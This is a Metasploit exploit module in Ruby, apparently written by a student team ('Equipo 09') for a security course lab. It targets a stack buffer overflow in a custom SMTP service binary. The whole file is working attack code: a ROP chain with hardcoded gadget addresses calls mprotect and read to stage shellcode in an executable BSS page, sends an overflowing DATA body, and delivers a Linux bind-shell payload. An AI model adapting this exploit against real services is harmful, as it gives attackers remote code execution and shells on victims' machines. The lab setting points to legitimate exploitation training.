class MetasploitModule < Msf::Exploit::Remote
  Rank = GreatRanking

  include Msf::Exploit::Remote::Tcp

  def initialize(info = {})
    super(update_info(info,
      'Name'    => 'SMTP Buffer Overflow ret2mprotect (SSI Equipo 09)',
      'Author'  => ['Equipo 09'],
      'License' => MSF_LICENSE,
      'Platform' => 'linux',
      'Arch'    => ARCH_X86,
      'Payload' => { 'Space' => 0x400, 'BadChars' => '' },
      'DefaultOptions' => {
        'PAYLOAD'     => 'linux/x86/shell_bind_tcp',
        'WfsDelay'    => 10,
        'PrependFork' => true
      },
      'Targets' => [[ 'smtp1.32.bin', {
        Offset: 396, Mprotect: 0x0807eca0, Read: 0x0807d730,
        Pop3Ret: 0x0807fbfc, BssPage: 0x08110000, BssSc: 0x08110800,
        PageLen: 0x1000, Prot: 7, ScLen: 0x400 } ]],
      'DefaultTarget' => 0
    ))
    register_options([ Opt::RHOST('10.6.31.40'), Opt::RPORT(4209) ])
  end

  def build_rop
    t = target
    [ t[:Mprotect], t[:Pop3Ret], t[:BssPage], t[:PageLen], t[:Prot],
      t[:Read], t[:Pop3Ret], 0, t[:BssSc], t[:ScLen], t[:BssSc] ].pack('V*')
  end

  def exploit
    rop = build_rop
    fail_with(Failure::BadConfig, 'ROP con 0x0a') if rop.include?("\x0a")

    connect
    ['MAIL FROM: a', 'RCPT TO: b', 'DATA'].each { |c| sock.put(c + "\n"); sock.get_once(-1, 3) }

    sock.put(rand_text_alpha(target[:Offset]) + rop + "\n.\n")
    Rex.sleep(0.5)
    sock.put(payload.encoded)
    handler
  end
end
